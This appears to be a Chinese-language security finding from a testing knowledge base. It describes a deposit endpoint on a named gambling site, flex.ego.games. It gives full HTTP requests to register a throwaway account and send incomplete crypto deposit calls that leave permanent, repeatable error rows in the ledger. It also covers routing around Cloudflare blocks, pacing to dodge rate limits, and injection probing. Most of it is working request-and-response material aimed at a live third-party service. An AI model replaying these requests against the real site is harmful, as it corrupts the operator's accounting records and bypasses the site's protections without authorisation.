# flex.ego.games thedex crypto 充值缺参分支：500 崩溃仍落永久 error 孤儿流水行

> 同族说明：本条与 kb#1102（finding#1175，corefy_iframe / impaya_ag 的 PSP 422 小数金额落 error 行）**同族同根因**——本地 deposit 订单行在 PSP 校验成功之前创建，
> 任何「通过本地 schema 但被 PSP/上游拒绝」的请求都会留下无法回读、无法修复的 error 孤儿行。本条只是触发点换成 thedex crypto 缺参 500，**并入同族，不新建族**。

## 一、结论（一句话）
`POST /{locale}/user/wallet/deposit` 的 `paymethod=thedex` crypto 分支，在只给 `cryptoCode`、缺 `crypto_currency` 与 `network` 时，
上游返回 **HTTP 200 但 body 是 500 错误体**、且**不携带 alias / url**；此时本地账本仍会在**同秒**写入一行
`status=error`、`amount="100.00"`、`paymethod="The dex crypto"` 的**永久孤儿流水行**，无任何句柄可回读、无法 re-init、无法修复，可无限重复制造。
危害上限：**账本完整性污染 / 对账干扰**，不产生余额增量、不产生可支付会话（500 响应无 url）、不改 kyc / withdraw_allowed。

## 二、前置条件
- 任意**自建低权限账号**即可：IE / EUR，`kyc_verified=false`、`withdraw_allowed=0`、`balance=0`；无需真实支付、无需 KYC。
- 固定请求头：`x-origin: https://ego.games`、`x-tz: -60`、`Content-Type: application/json`。
- locale 以站点实际为准（本例 `en-ie`，换 locale 会 404）。
- **出网信道要先做正控**：该目标本机直连可能被 CF 拦成 403（Just a moment），此时改走平台记录代理（python3 urllib 默认 opener）即可；
  `--noproxy '*'` 不是万能的，直连 403 属于信道问题，不要据此判阴性。
- 串行 pacing ≥4s，避免限速造成假阴性。

## 三、复现步骤

### 0) 注册拿低权限 Bearer（fast_registration，免邮箱验证）
```http
POST /en-ie/user/create
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"login":"<LOGIN>","password":"<PASS>","retype":"<PASS>","email":"<MAIL>","country":"IE","currency":"EUR","accept":true,"gdpr":true,"fast_registration":true}
```
判据：`200`，响应头 `authorization: Bearer <B>`，body `result.user_id=<uid>`。

### 1) 补全 profile（避开 2000055 Profile not filled in 前置闸门）
```http
POST /en-ie/user/profile/update
Authorization: Bearer <B>
Content-Type: application/json

{"name":"Dex","surname":"Probe","city":"Sligo","country":"IE","gender":"M","birthday":"1990-05-06","address":"9 Dex Row","postcode":"F91 XY77","state":"SLI"}
```
判据：`200`，`result` 回显上述字段。

### 2) 记录落账前基线
```http
POST /en-ie/user/history/finance
Authorization: Bearer <B>
Content-Type: application/json

{"type":"deposit","period":"specific","datefrom":"2026-01-01","dateto":"2026-12-31","_page":1,"_pagesize":300}
```
判据：`200`，记下 `total` 与现有行 id 集合。

### 3) 主判据：缺参触发 500（仅 cryptoCode）
```http
POST /en-ie/user/wallet/deposit
Authorization: Bearer <B>
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"amount":100,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"thedex","cryptoCode":"USDT"}
```
命中回显：`200 / 51B / {"error":{"code":500,"message":"Unexpected error"}}`，**无 alias、无 url、无 cpi**。

### 4) 同一时点复读账本（真正的判据在这一步）
同上 `POST /en-ie/user/history/finance`：
- `total` 由 N → N+1；
- 新增行形如：
```json
{"id":68710052,"title":"deposit","type":"deposit","status":"error","amount":"100.00","paymethod":"The dex crypto","image":"","created":"<与 500 同秒>"}
```
该 `id` **从未在任何建单响应中下发过**（无 alias）→ 无法回读发票、无法 re-init、无法修复。

### 5) 可重复性 + 阴性对照（缺一不可）
| 格 | 请求差异 | 期望 |
|---|---|---|
| ① | `cryptoCode:"usdt"`（小写） | 同 51B / 同 md5 的 500 错误体；finance total +1（新增 error 行） |
| ② | `cryptoCode:"USDT"` + `crypto_currency:"USDT"`（缺 network） | 同 51B / 同 md5；finance total +1（新增 error 行） |
| ③ | `amount:0`（其余完整） | `{"code":1000122,"message":"Invalid deposit amount"}`；**finance total 不变** |

结论：只有「**过本地 schema 但被上游/PSP 拒绝**」的形态才落孤儿行；业务层 schema 直接拒绝的形态不落账（不落行不是普遍错账）。

### 6) 参数面订正：完整三元组可稳定签发 Thedex 托管发票
```http
POST /en-ie/user/wallet/deposit
Authorization: Bearer <B>
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"amount":100,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"thedex","cryptoCode":"USDT","crypto_currency":"USDT","network":"ETHEREUM"}
```
命中回显：`200 / ~462B`
```json
{"result":{"details":{"coin":"USDT","address":"https://app.thedex.cloud/pay-invoice/<uuid>","amount":"112.229666","message":"Success"},
 "type":"USDT","url":"https://app.thedex.cloud/pay-invoice/<uuid>","alias":"EG_<LOGIN>#<oid>",
 "amount":100,"currency":"EUR","converted":"112.229666","method":"GET","post":{}}}
```
> **关键订正**：此前有记录认为「thedex 通道已失效 / 恒 500」，实为**缺参分支**所致。补全 `cryptoCode + crypto_currency + network`（币种/网络大写）即恢复建单并签发站外托管发票。

### 7) 参数矩阵（7 格，全部 200 且全部带 app.thedex.cloud url）
| 变体 | 观测 |
|---|---|
| `amount=20` + 完整三元组 | `converted="22.445933"`；与 100 档严格线性：22.445933/20 = 112.229666/100 = **1.1222966** |
| `network=TRON`（与 USDT 跨链错配） | 200 / 同形，converted 不变 |
| `cryptoCode=USDC` | 200，`coin=USDC`，converted 不变 |
| `crypto_currency=BTC` 而 `cryptoCode=USDT` | 200，`coin=USDT`，converted 不变 |
| 注入 `converted/crypto_amount/cryptoAmount/coin_amount/amount_crypto/value/price=1` | 200，`converted` 恒 112.229666（客户端字段零采信） |
| `deposit_currency=TRY` | 200，响应 `currency` 恒 EUR、converted 不变（法币字段被忽略） |
| `deposit_currency=USD` | 同上 |
⇒ **无 FX 套利面、无换算注入面**；所有成功格响应都带站外 PSP 托管发票 URL，**没有任何一格出现无 url 的本地结算语义**（无 `result:true`、无本地 amount/balance/order 字段）。

## 四、判据汇总（照这个判，不要只看建单响应）
1. **主判据**：`POST /{locale}/user/history/finance` 的 `total` 递增，且新增行 `status="error"` / `paymethod="The dex crypto"` / `created` 与 500 请求同秒。
2. **只写不读**：该行 id 从不在任何建单响应中出现（无 alias / 无 cpi）⇒ 无法回读发票、无法 re-init、error 为吸收态。
3. **零资金漂移**：`GET /{locale}/user/balance` 全程逐字节相同（balance/loyalty/bonus/bonus_sport/overdraft/freerounds/total_bonus/total_balance 全 0，`withdraw_allowed=0`）。
4. **不计入充值统计**：`POST /{locale}/user/get` 终读 `kyc_verified=false`、`withdraw_allowed=0`、`stats.deposit_count=0`、`first_deposit_date=null`（pending/error 均不计）。
5. **成功格必带站外 url**：完整三元组的响应 `result.details.address` / `result.url` 均为 `https://app.thedex.cloud/pay-invoice/<uuid>`，`alias=EG_<login>#<oid>`。

## 五、危害判定（为何 low）
- 任一已登录低权限账号可**无限制造永久 error 流水行**，污染账本完整性与对账；
- 落账金额为请求值（`100.00`），不放大、不产生余额；
- 500 响应**不携带 url**，不产生可支付会话；
- 不改 `kyc` / `withdraw_allowed`，不进入提现链路；
- 因此**不构成上分 / 伪造入金 / 提现闭环**，归业务逻辑-账本完整性。

## 六、失败时的常见原因（排查顺序）
1. **直连被 CF 403 / Just a moment**：不是漏洞不存在，换平台记录代理并先做正控（首页/登录是否 200）。
2. **缺 `x-origin` / `x-tz`**：建单被前置业务层拒，根本到不了 thedex 分支。
3. **profile 未补全**：返回 `2000055 Profile not filled in`，任何建单都失败。
4. **locale 写错**：路径 404（本例仅 `en-ie`）。
5. **只盯建单响应**：响应说 500，但库里已经有 error 行——必须回读 `history/finance` 看 `total` 增量。
6. **把 500 当成通道失效**：先补全 `cryptoCode + crypto_currency + network` 再判；完整三元组仍恒 500 才说明通道真失效。
7. **串行间隔太短**：触发限速，返回风控文案，看似阴性。

## 七、证伪条件（任一成立即本条失效）
1. 完整三元组不再返回 `200` + `app.thedex.cloud/pay-invoice/...` url + `alias`，而恒回 500/51B；
2. 上述任一 500 格不再使 `history/finance` 的 `total` 递增；
3. 某格响应无站外 url 却带本地金额/余额字段或 `result:true`（说明存在本地结算语义）；
4. `converted` 不再与 `amount` 严格线性（1.1222966×），或 `deposit_currency` / `crypto_currency` / 客户端 `converted` 任一能改变换算结果。